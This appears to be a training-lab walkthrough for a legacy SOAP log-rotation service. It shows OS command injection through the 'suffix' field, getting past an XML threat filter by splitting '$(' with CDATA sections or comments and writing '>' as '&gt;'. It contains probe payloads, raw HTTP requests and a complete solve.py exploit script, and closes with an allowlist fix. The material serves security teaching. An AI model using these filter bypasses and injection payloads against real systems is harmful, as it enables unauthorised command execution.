# Walkthrough — Legacy agent service: log rotation behind an XML threat filter

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/LogRotation` ·
**Worker:** `rotate-agent-01` (Debian, `/bin/sh` = dash)

**Very Hard — the rules this lab meets:** *layered defences* (NexaOps' XML threat protection rule set on the raw
body, then the agent's own check of the value it receives, and a reply that never carries output) and *a quirk to
identify first* (what the XML parser does after the raw rule set has looked: CDATA sections and comments are joined
into one value, `&gt;` becomes `>`).

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/LogRotation?wsdl"
   ```

   - `ListLogs` names the agent's logs and the archived copies;
   - `RotateLog(logName, suffix)` "copies a log into the archive folder as logName.suffix. Returns whether the
     copy succeeded." The suffix is "a date (2026-12-03) or a sequence number (20261203). Up to 80 characters.";
   - `FetchArchivedLog(name)` "returns a file from the archive folder";
   - requests pass the "XML threat protection rule set … (rule 932-SHELL: shell metacharacters in element values;
     rule 941-ENC: numeric character references)".

## 2. Use the service normally

2. A helper for the three operations (the body is passed as the argument, in single quotes, so the shell leaves
   it alone):

   ```bash
   rot() {   # rot <operation> <body XML>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:logrotation:v1/$1\"" --data-binary @- "$NX/soap/LogRotation" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:logrotation:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   rotate() {  # rotate <suffix as XML text>
     rot RotateLog "<t:RotateLog><logName>agent.log</logName><suffix>$1</suffix></t:RotateLog>"
   }
   rot ListLogs '<t:ListLogs/>'
   rotate '2026-12-03'
   rot FetchArchivedLog '<t:FetchArchivedLog><name>agent.log.2026-12-03</name></t:FetchArchivedLog>'
   ```

   `ListLogs` returns `agent.log`, `nginx-access.log` and `syslog`, and the archived copies
   `agent.log.20261201` and `syslog.20261202`. `RotateLog` answers
   `<archivedAs>agent.log.2026-12-03</archivedAs><status>rotated</status><size>267</size>`, and
   `FetchArchivedLog` returns the copy in `content`.

## 3. Map the two filters

3. Shell characters, one at a time:

   ```bash
   rotate '1;id'          # Rule 932-SHELL: shell metacharacter ';' in an element value.
   rotate '1|id'          # Rule 932-SHELL … '|'
   rotate '$(id)'         # Rule 932-SHELL … '$('
   rotate '1 `id`'        # Rule 932-SHELL … '`'
   rotate '1 > x'         # Rule 932-SHELL … '>'
   ```

   Each one is a `soap:Client` fault, "The request was blocked by XML threat protection.", with the rule in
   `detail`. The rule set looks at the XML text: a raw `>` inside an element is well-formed XML, and it is still
   refused.

4. The escapes lab 27 used:

   ```bash
   rotate '&#x3b;id'          # Rule 941-ENC: numeric character reference in an element value.
   rotate '&#36;(id)'         # Rule 941-ENC
   ```

   Numeric character references are refused outright now. XML's named escapes are not:

   ```bash
   rotate '1 &amp;&amp; id'   # soap:Client: suffix may not contain ; | & or line breaks.
   rotate '1 &gt; x'          # <archivedAs>agent.log.1 &gt; x</archivedAs><status>rotated</status>
   ```

   The first one passed the rule set and reached the agent, which has its own check: `;`, `|`, `&` and line
   breaks. The second one passed both: `&gt;` became `>`, dash ran `cp logs/agent.log archive/agent.log.1 > x`
   (an empty redirection) and the copy worked. Try `rotate '1 &gt; archive/probe.txt'`: `ListLogs` now shows
   an empty `probe.txt` in the archive. A redirection works and writes where it points.

5. What is left: the agent refuses `;`, `|`, `&` and new lines, but not `$(…)`, backticks or `>`. The rule set
   refuses `$(` and backticks, so a command substitution has to get past the rule set some other way.

## 4. Fingerprint what the parser does after the rule set

6. The rule set reads the raw body; the service reads what the XML parser makes of it. Two XML constructs change
   the text without being text: a CDATA section (`<![CDATA[…]]>`, whose content is taken literally) and a
   comment (`<!-- … -->`, which is dropped). Send the suffix split by each one:

   ```bash
   rotate '1 $<![CDATA[(]]>id)'
   rotate '1 $<!-- -->(id)'
   ```

   Neither is blocked. Both answer `<archivedAs>agent.log.1 $(id)</archivedAs><status>failed</status>`: the
   parser joined `1 $`, `(` and `id)` into one value, `$(id)` reached dash, and `id` ran — its output became
   extra arguments of `cp`, so the copy failed. The rule set saw `1 $` and `id)` (the text between a `>` and the
   next `<`), never `$(`.

7. `RotateLog` never returns what ran. But the copy goes to `archive/`, and `FetchArchivedLog` serves `archive/`.

## 5. Execute the objective

8. Run `id` inside the substitution, redirect its output into the archive, and read it back:

   ```bash
   rotate '1 $<![CDATA[(]]>id &gt; archive/id.txt)'
   rot FetchArchivedLog '<t:FetchArchivedLog><name>id.txt</name></t:FetchArchivedLog>'
   ```

   The agent receives `1 $(id > archive/id.txt)` and runs
   `cp logs/agent.log archive/agent.log.1 $(id > archive/id.txt)`. dash runs `id` with its output in
   `archive/id.txt`; the substitution prints nothing, so `cp` copies `agent.log.1` and the reply is `rotated`.
   `FetchArchivedLog` returns:

   ```xml
   <name>id.txt</name><size>66</size><content>uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)
   </content>
   ```

   The comment split works the same way: `1 $<!-- -->(id &gt; archive/id.txt)`. So do backticks, each in its own
   CDATA section: ``1 <![CDATA[`]]>id &gt; archive/id.txt<![CDATA[`]]>``. One CDATA section around the whole
   command does not pass: the rule set's "text after a `>`" starts again at the `>` inside it and finds the
   closing backtick.

The two requests as raw HTTP:

```http
POST /soap/LogRotation HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:logrotation:v1/RotateLog"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:logrotation:v1">
  <soapenv:Header>
    <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
      <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
        <wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken>
    </wsse:Security>
  </soapenv:Header>
  <soapenv:Body>
    <t:RotateLog><logName>agent.log</logName><suffix>1 $<![CDATA[(]]>id &gt; archive/id.txt)</suffix></t:RotateLog>
  </soapenv:Body>
</soapenv:Envelope>
```

```http
POST /soap/LogRotation HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:logrotation:v1/FetchArchivedLog"

<soapenv:Envelope …same header…>
  <soapenv:Body><t:FetchArchivedLog><name>id.txt</name></t:FetchArchivedLog></soapenv:Body>
</soapenv:Envelope>
```

## Why it works

Three layers each checked something real, and none checked what dash would get. The rule set reads bytes: it
cannot see a `$(` that only exists once a CDATA section or a comment has been folded into the text around it, and
it lets XML's own escapes through so that escaped markup does not raise false alarms. The parser then builds the
value the service uses — `1 $(id > archive/id.txt)`. The agent's denylist covers command separators, not command
substitution or redirection, and the suffix is pasted into a command line. Hiding the output only moved it: the
command can write into the folder another operation serves.

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `FetchArchivedLog` returns an archived file holding `id`'s output (`uid=…(…)`) and `id` ran inside
a `logs.rotate` operation in vulnerable mode. A file with the same text put there any other way does not count.
Resetting the lab restores the logs and the two archived copies.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the archive).
2. `rotate '2026-12-03'` and `rotate '20261203'` still work, and `FetchArchivedLog` still returns the copies.
3. `rotate '1 $<![CDATA[(]]>id &gt; archive/id.txt)'` now gets a `soap:Client` fault, "suffix must be a
   sequence number (up to 8 digits) or a date (YYYY-MM-DD).", and `FetchArchivedLog id.txt` finds no such file.

## Why the fix works

```python
SUFFIX_RE = re.compile(r"[0-9]{1,8}|[0-9]{4}-[0-9]{2}-[0-9]{2}")

if not SUFFIX_RE.fullmatch(suffix):
    raise UserError(SUFFIX_RULE)
target = _archive(ctx) / f"{log}.{suffix}"
shutil.copyfile(ctx.path("logs", log), target)
```

The check runs on the decoded value the agent uses, and it says what a suffix *is* (digits or a date) instead of
listing what it must not hold, so no encoding and no shell character matters. The copy is done in Python, so no
shell ever reads the suffix. A rule set on the raw body can stay as an extra layer, but it cannot be the defence:
it sees a different string from the one that is used.

## Solution script

`solve.py` (in this lab's folder) does all of the above with the Python standard library:
`python3 solve.py --url http://127.0.0.1:8480`. It stops with exit status 1 as soon as a step is refused — for
example against the secure build.

```python
#!/usr/bin/env python3
"""Lab 47 solution: a log rotation suffix past an XML threat filter (CDATA, &gt; and a redirection).

Signs in as marcus.chen, copies the API key from My account and calls the LogRotation SOAP service with a
WS-Security UsernameToken. It maps both filters from their faults, then rotates agent.log with the suffix
1 $<![CDATA[(]]>id &gt; archive/id.txt) - the XML parser joins it into 1 $(id > archive/id.txt) after the raw
filter has looked - and reads id's output back with FetchArchivedLog. Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import http.cookiejar
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:logrotation:v1"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
OUTPUT = "id.txt"
SUFFIX = f"1 $<![CDATA[(]]>id &gt; archive/{OUTPUT})"      # written into the XML as it is: not escaped again


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def soap(self, operation, fields):
        """Calls an operation. `fields` is a list of (name, XML text) pairs, sent exactly as given.
        Returns (response element, None) or (None, fault text)."""
        body = "".join(f"<{name}>{text}</{name}>" for name, text in fields)
        envelope = (f'<soapenv:Envelope xmlns:soapenv="{SOAP11}" xmlns:t="{NS}" xmlns:wsse="{WSSE}">'
                    f"<soapenv:Header><wsse:Security><wsse:UsernameToken><wsse:Username>{USER}</wsse:Username>"
                    f'<wsse:Password Type="PasswordText">{self.key}</wsse:Password></wsse:UsernameToken>'
                    f"</wsse:Security></soapenv:Header><soapenv:Body><t:{operation}>{body}</t:{operation}>"
                    f"</soapenv:Body></soapenv:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/LogRotation", data=envelope.encode(), method="POST",
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                reply = response.read()
        except urllib.error.HTTPError as exc:
            reply = exc.read()
        root = ET.fromstring(reply)
        fault = root.find(f".//{{{SOAP11}}}Fault")
        if fault is not None:
            text = fault.findtext("faultstring", "")
            detail = fault.findtext("detail/message")
            return None, f"{text} {detail}" if detail else text
        return root.find(f"{{{SOAP11}}}Body")[0], None


def items(element, name):
    return [item.findtext("name") for item in element.find(name)]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    listed, fault = nx.soap("ListLogs", [])
    if fault:
        fail(f"ListLogs: {fault}")
    print(f"[+] {listed.findtext('agent')}: logs {items(listed, 'logs')}, archived {items(listed, 'archived')}")

    # 1. The two layers, mapped from their faults: the raw-body rules, then the agent's own check.
    for probe in ("1;id", "&#x24;(id)", "1 &amp;&amp; id"):
        _, fault = nx.soap("RotateLog", [("logName", "agent.log"), ("suffix", probe)])
        print(f"[+] suffix {probe!r:16} -> {fault or 'accepted'}")

    # 2. The suffix: CDATA hides "(" from the raw rules and &gt; is an XML escape they skip; the parser joins
    #    both into "1 $(id > archive/id.txt)". dash runs id for the command substitution and the redirection
    #    writes its output into the archive folder; the substitution itself is empty, so cp still succeeds.
    rotated, fault = nx.soap("RotateLog", [("logName", "agent.log"), ("suffix", SUFFIX)])
    if fault:
        fail(f"RotateLog was refused: {fault}")
    print(f"[+] RotateLog suffix {SUFFIX} -> {rotated.findtext('status')}, archived as "
          f"{rotated.findtext('archivedAs')!r}")

    # 3. RotateLog never returns output, but FetchArchivedLog serves the archive folder.
    fetched, fault = nx.soap("FetchArchivedLog", [("name", OUTPUT)])
    if fault:
        fail(f"FetchArchivedLog {OUTPUT} was refused: {fault}")
    content = fetched.findtext("content", "").strip()
    print(f"[+] FetchArchivedLog {OUTPUT}: {content}")
    if not content.startswith("uid="):
        fail("the archived file does not hold id's output")
    print("[+] id ran on rotate-agent-01 and its output was served from the archive — lab solved")


if __name__ == "__main__":
    main()
```
